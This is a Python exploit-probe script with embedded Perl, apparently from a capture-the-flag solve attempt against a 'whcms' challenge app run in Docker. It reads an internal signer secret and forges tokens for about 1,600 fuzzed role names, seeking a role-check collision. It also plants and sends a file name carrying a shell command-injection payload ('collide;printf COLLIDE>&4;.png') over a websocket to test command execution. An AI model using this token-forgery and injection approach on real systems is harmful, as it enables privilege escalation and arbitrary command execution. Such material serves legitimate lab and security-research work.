#!/usr/bin/env python3
import itertools
import json
import os
from pathlib import Path
import shutil
import string
import subprocess
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "native_comparator_collision_probe"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex06-comparator-collision"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / "collide;printf COLLIDE>&4;.png"
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def candidates():
    roles = {"admin", "member", "whale", "reader", "root", "owner", "user", "guest", "adm", "admi", "admin0", "admin1", "xadmin", "adminx", "memberx", "xmember"}
    alpha = string.ascii_lowercase + string.digits + "_-"
    for base in ["admin", "member"]:
        for i in range(len(base)):
            roles.add(base[:i] + base[i + 1 :])
            for ch in alpha:
                roles.add(base[:i] + ch + base[i + 1 :])
                roles.add(base[:i] + ch + base[i:])
        for ch in alpha:
            roles.add(base + ch)
            roles.add(ch + base)
    for n in range(1, 4):
        for tup in itertools.product("admienmbr012_", repeat=n):
            roles.add("".join(tup))
    return sorted(roles)[:1600]


INNER_PROBE = r'''
use strict;
use warnings;
use IO::Socket::INET;
use IO::Socket::UNIX;

my $roles_path = $ENV{"ROLES"};
my $out_path = $ENV{"OUT"};
my $secret = $ENV{"SECRET"};
my $sock_path = $ENV{"SOCK"};
my $process_name = "collide;printf COLLIDE>&4;.png";

sub jesc {
    my ($s) = @_;
    $s = "" unless defined $s;
    $s =~ s/\\/\\\\/g;
    $s =~ s/"/\\"/g;
    $s =~ s/\r/\\r/g;
    $s =~ s/\n/\\n/g;
    $s =~ s/([\x00-\x1f])/sprintf("\\u%04x", ord($1))/eg;
    return '"' . $s . '"';
}

sub sign_role {
    my ($role) = @_;
    my $body = '{"username":"whale","role":' . jesc($role) . '}';
    my $s = IO::Socket::INET->new(PeerAddr => "127.0.0.1", PeerPort => 9100, Proto => "tcp", Timeout => 4);
    die "signer_connect_failed" unless $s;
    print $s "POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\nContent-Length: " . length($body) . "\r\nx-whcms-internal: $secret\r\nConnection: close\r\n\r\n$body";
    local $/;
    my $raw = <$s>;
    close $s;
    my ($status) = $raw =~ m{^HTTP/\S+\s+(\d+)};
    my ($token) = $raw =~ m{"token"\s*:\s*"([^"]+)"};
    return ($status || 0, $token || "");
}

sub recv_exact {
    my ($s, $n) = @_;
    my $buf = "";
    while (length($buf) < $n) {
        my $tmp = "";
        my $r = sysread($s, $tmp, $n - length($buf));
        return undef unless $r;
        $buf .= $tmp;
    }
    return $buf;
}

sub recv_frame {
    my ($s) = @_;
    eval {
        local $SIG{ALRM} = sub { die "timeout\n" };
        alarm 1;
        my $h = recv_exact($s, 2);
        alarm 0;
        return undef unless defined $h;
        my ($b1, $b2) = unpack("CC", $h);
        my $n = $b2 & 0x7f;
        if ($n == 126) {
            $n = unpack("n", recv_exact($s, 2));
        } elsif ($n == 127) {
            my @q = unpack("NN", recv_exact($s, 8));
            $n = $q[0] * 4294967296 + $q[1];
        }
        my $mask = ($b2 & 0x80) ? recv_exact($s, 4) : "";
        my $data = recv_exact($s, $n);
        if ($mask) {
            my $out = "";
            for my $i (0 .. length($data)-1) {
                $out .= chr(ord(substr($data,$i,1)) ^ ord(substr($mask,$i % 4,1)));
            }
            $data = $out;
        }
        return $data;
    } || undef;
}

sub frame_text {
    my ($txt) = @_;
    my $mask = "Role";
    my $n = length($txt);
    my $hdr = $n < 126 ? pack("CC", 0x81, 0x80 | $n) : pack("CCn", 0x81, 0x80 | 126, $n);
    my $masked = "";
    for my $i (0 .. $n-1) {
        $masked .= chr(ord(substr($txt,$i,1)) ^ ord(substr($mask,$i % 4,1)));
    }
    return $hdr . $mask . $masked;
}

sub ws_test {
    my ($token) = @_;
    my $s = IO::Socket::UNIX->new(Type => SOCK_STREAM(), Peer => $sock_path);
    die "ws_connect_failed" unless $s;
    print $s "GET /ws HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
    my $hs = "";
    while ($hs !~ /\r\n\r\n/) {
        my $tmp = "";
        sysread($s, $tmp, 1024);
        $hs .= $tmp;
    }
    my @recv = ();
    my $r = recv_frame($s);
    push @recv, $r if defined $r;
    for my $msg (
        '{"type":"auth","token":' . jesc($token) . '}',
        '{"type":"process","name":' . jesc($process_name) . '}'
    ) {
        print $s frame_text($msg);
        while (defined(my $got = recv_frame($s))) {
            push @recv, $got;
        }
    }
    close $s;
    return @recv;
}

open my $rf, "<", $roles_path or die $!;
my @roles = map { chomp; $_ } <$rf>;
close $rf;
open my $of, ">", $out_path or die $!;
for my $role (@roles) {
    eval {
        my ($status, $token) = sign_role($role);
        my @recv = $token ? ws_test($token) : ();
        print $of '{"role":' . jesc($role) . ',"sign_status":' . int($status) . ',"signed":' . ($token ? "true" : "false") . ',"recv":[' . join(",", map { jesc($_) } @recv) . "]}\n";
    } or do {
        my $err = $@ || "unknown";
        print $of '{"role":' . jesc($role) . ',"error":"perl","message":' . jesc($err) . "}\n";
    };
    select undef, undef, undef, 0.01;
}
close $of;
'''


def start_container():
    run(["docker", "rm", "-f", NAME])
    sh = """
set -eu
cp /work/solve/attempt-codex-06/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/solve/attempt-codex-06/native_comparator_collision_probe/sock/whws.sock
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-06/native_comparator_collision_probe/signer.stdout 2> /work/solve/attempt-codex-06/native_comparator_collision_probe/signer.stderr &
PUBLIC_KEY_PATH=/app/config/uov_public.bin WS_SOCKET_PATH=/work/solve/attempt-codex-06/native_comparator_collision_probe/sock/whws.sock gosu whcms /tmp/whws_inner > /work/solve/attempt-codex-06/native_comparator_collision_probe/inner.stdout 2> /work/solve/attempt-codex-06/native_comparator_collision_probe/inner.stderr &
echo $! > /work/solve/attempt-codex-06/native_comparator_collision_probe/inner.pid
sleep 900
""".strip()
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(120):
        if proc.poll() is not None:
            raise RuntimeError("container exited before socket")
        if SOCK.exists():
            return proc
        time.sleep(0.2)
    raise RuntimeError("socket not ready")


def main():
    reset_runtime()
    roles = candidates()
    (OUT / "roles.txt").write_text("\n".join(roles) + "\n")
    (OUT / "inner_probe.pl").write_text(INNER_PROBE)
    proc = None
    try:
        proc = start_container()
        env = (
            f"ROLES=/work/solve/attempt-codex-06/native_comparator_collision_probe/roles.txt "
            f"OUT=/work/solve/attempt-codex-06/native_comparator_collision_probe/probe_rows.jsonl "
            f"SECRET=$(cat /run/whcms/signer_secret) "
            f"SOCK=/work/solve/attempt-codex-06/native_comparator_collision_probe/sock/whws.sock "
            "perl /work/solve/attempt-codex-06/native_comparator_collision_probe/inner_probe.pl"
        )
        got = run(["docker", "exec", NAME, "/bin/bash", "-lc", env], timeout=180)
        (OUT / "probe_exec.stdout").write_text(got.stdout)
        (OUT / "probe_exec.stderr").write_text(got.stderr)
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()

    rows = []
    for line in (OUT / "probe_rows.jsonl").read_text(errors="replace").splitlines():
        try:
            rows.append(json.loads(line))
        except Exception:
            pass
    signed = [r for r in rows if r.get("signed")]
    auth_ok = [r for r in signed if any('"auth","ok":true' in x for x in r.get("recv", []))]
    process_ok = [r for r in signed if any('"process","ok":true' in x for x in r.get("recv", []))]
    nonadmin_process_ok = [r for r in process_ok if r.get("role") != "admin"]
    summary = {
        "candidate_count": len(roles),
        "row_count": len(rows),
        "signed_count": len(signed),
        "signed_roles": [r["role"] for r in signed[:200]],
        "auth_ok_roles": [r["role"] for r in auth_ok],
        "process_ok_roles": [r["role"] for r in process_ok],
        "nonadmin_process_ok_roles": [r["role"] for r in nonadmin_process_ok],
        "errors": [r for r in rows if "error" in r][:10],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    lines = [
        "# Native Comparator Collision Probe",
        "",
        f"- candidate_count: `{summary['candidate_count']}`",
        f"- row_count: `{summary['row_count']}`",
        f"- signed_count: `{summary['signed_count']}`",
        f"- auth_ok_roles: `{summary['auth_ok_roles']}`",
        f"- process_ok_roles: `{summary['process_ok_roles']}`",
        f"- nonadmin_process_ok_roles: `{summary['nonadmin_process_ok_roles']}`",
        "",
        "## Signed Roles Prefix",
    ]
    for role in summary["signed_roles"][:80]:
        lines.append(f"- `{role}`")
    (OUT / "summary.md").write_text("\n".join(lines) + "\n")
    print((OUT / "summary.md").read_text())


if __name__ == "__main__":
    main()
